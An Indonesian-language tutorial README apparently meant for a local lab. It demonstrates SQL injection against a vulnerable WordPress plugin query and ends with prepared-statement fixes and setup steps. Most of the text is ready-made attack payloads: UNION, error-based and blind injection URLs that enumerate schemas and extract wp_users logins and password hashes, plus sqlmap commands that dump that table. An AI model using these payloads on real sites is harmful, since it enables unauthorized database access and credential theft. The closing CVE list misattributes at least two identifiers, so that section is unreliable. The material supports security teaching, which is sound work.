# WordPress SQL Injection Demo - Educational Purpose

⚠️ **WARNING**: Materi ini hanya untuk tujuan edukasi dan testing pada sistem Anda sendiri!

## Apakah WordPress Bisa Terkena SQL Injection?

**YA**, WordPress bisa terkena SQL injection jika:
1. Plugin atau theme menggunakan query SQL yang tidak aman
2. Input user tidak di-sanitize dengan benar
3. Tidak menggunakan prepared statements

## Contoh Kasus Vulnerable

### 1. Kode Vulnerable (Lihat: vulnerable-plugin.php)

```php
// VULNERABLE CODE
$product_id = $_GET['product_id'];
$query = "SELECT * FROM wp_products WHERE id = " . $product_id;
$results = $wpdb->get_results($query);
```

**Masalah**: Input langsung dimasukkan ke query tanpa validasi.

---

## Contoh Exploit SQL Injection

### URL Normal (Tidak Berbahaya)
```
https://example.com/?search_product=1&product_id=1
```

### 1. Melihat Versi Database
```
https://example.com/?search_product=1&product_id=1 AND 1=2 UNION SELECT NULL,VERSION(),NULL,NULL--
```

### 2. Melihat Semua Database
```
https://example.com/?search_product=1&product_id=1 AND 1=2 UNION SELECT NULL,schema_name,NULL,NULL FROM information_schema.schemata--
```

### 3. Melihat Semua Tabel dari Database Tertentu
```
https://example.com/?search_product=1&product_id=1 AND 1=2 UNION SELECT NULL,table_name,NULL,NULL FROM information_schema.tables WHERE table_schema='wordpress_db'--
```

### 4. Melihat Struktur Kolom dari Tabel wp_users
```
https://example.com/?search_product=1&product_id=1 AND 1=2 UNION SELECT NULL,column_name,NULL,NULL FROM information_schema.columns WHERE table_name='wp_users'--
```

### 5. Mengambil Data User (Username & Password Hash)
```
https://example.com/?search_product=1&product_id=1 AND 1=2 UNION SELECT NULL,CONCAT(user_login,':',user_pass),user_email,NULL FROM wp_users--
```

### 6. Melihat Semua Tabel WordPress
```
https://example.com/?search_product=1&product_id=1 AND 1=2 UNION SELECT NULL,GROUP_CONCAT(table_name),NULL,NULL FROM information_schema.tables WHERE table_schema=DATABASE()--
```

### 7. Dump Semua Database yang Ada
```
https://example.com/?search_product=1&product_id=1 AND 1=2 UNION SELECT NULL,GROUP_CONCAT(schema_name SEPARATOR ', '),NULL,NULL FROM information_schema.schemata--
```

---

## Penjelasan Teknis

### UNION SELECT Attack
```sql
-- Query asli:
SELECT * FROM wp_products WHERE id = 1

-- Dengan injection:
SELECT * FROM wp_products WHERE id = 1 AND 1=2
UNION SELECT NULL,schema_name,NULL,NULL FROM information_schema.schemata--

-- Yang terjadi:
-- 1. "1 AND 1=2" membuat kondisi pertama FALSE
-- 2. UNION menggabungkan hasil dari query kedua
-- 3. Query kedua mengambil data dari information_schema (metadata database)
-- 4. "--" adalah comment SQL, mengabaikan sisa query
```

### Information Schema
MySQL/MariaDB memiliki database `information_schema` yang berisi metadata:
- `schemata` - daftar semua database
- `tables` - daftar semua tabel
- `columns` - daftar semua kolom

---

## Payload Testing (URL Encoded)

Jika ada karakter khusus yang perlu di-encode:

```
# Spasi = %20
# -- = --%20 atau --+
# UNION = UNION
# = = %3D

https://example.com/?search_product=1&product_id=1%20AND%201=2%20UNION%20SELECT%20NULL,schema_name,NULL,NULL%20FROM%20information_schema.schemata--+
```

---

## Error-Based SQL Injection

Jika UNION tidak bekerja, coba error-based:

```
# Trigger error untuk melihat struktur
https://example.com/?search_product=1&product_id=1'

# Extract data via error
https://example.com/?search_product=1&product_id=1 AND extractvalue(1,concat(0x7e,version()))--
```

---

## Blind SQL Injection

Jika tidak ada output langsung:

```
# Time-based
https://example.com/?search_product=1&product_id=1 AND SLEEP(5)--

# Boolean-based
https://example.com/?search_product=1&product_id=1 AND 1=1--  (True)
https://example.com/?search_product=1&product_id=1 AND 1=2--  (False)
```

---

## Automated Tools (Untuk Testing)

### SQLMap
```bash
# Basic scan
sqlmap -u "https://example.com/?search_product=1&product_id=1" --dbs

# Dump specific database
sqlmap -u "https://example.com/?search_product=1&product_id=1" -D wordpress_db --tables

# Dump specific table
sqlmap -u "https://example.com/?search_product=1&product_id=1" -D wordpress_db -T wp_users --dump
```

---

## Cara Mencegah SQL Injection di WordPress

Lihat file: `secure-plugin.php` untuk contoh kode yang aman.

### 1. Gunakan Prepared Statements
```php
// SECURE: Using $wpdb->prepare()
$product_id = $_GET['product_id'];
$query = $wpdb->prepare("SELECT * FROM wp_products WHERE id = %d", $product_id);
$results = $wpdb->get_results($query);
```

### 2. Validasi Input
```php
// Validate integer
$product_id = intval($_GET['product_id']);

// Sanitize text
$search = sanitize_text_field($_GET['search']);

// Sanitize SQL
$category = esc_sql($_GET['category']);
```

### 3. Gunakan WordPress Functions
```php
// Aman menggunakan fungsi WordPress
$user = get_user_by('id', intval($_GET['user_id']));
$posts = get_posts(array('author' => intval($_GET['author_id'])));
```

---

## Testing Environment Setup

1. Install XAMPP/WAMP/Local by Flywheel
2. Install WordPress
3. Install vulnerable plugin (untuk testing)
4. Coba payloads di atas
5. Monitor dengan query log atau Wireshark

---

## Referensi CVE WordPress SQL Injection

- **CVE-2022-21661**: WordPress Core SQL Injection (via WP_Query)
- **CVE-2023-2745**: WordPress Plugin - Easy Digital Downloads
- **CVE-2023-0669**: WordPress Plugin - School Management System

---

## Legal & Ethical Notice

⚠️ **PENTING**:
- Hanya test pada sistem Anda sendiri
- Jangan gunakan untuk unauthorized access
- SQL injection adalah **ILLEGAL** jika dilakukan tanpa izin
- Materi ini hanya untuk edukasi keamanan siber

## Lisensi
Educational/Demo purposes only - Not for production use
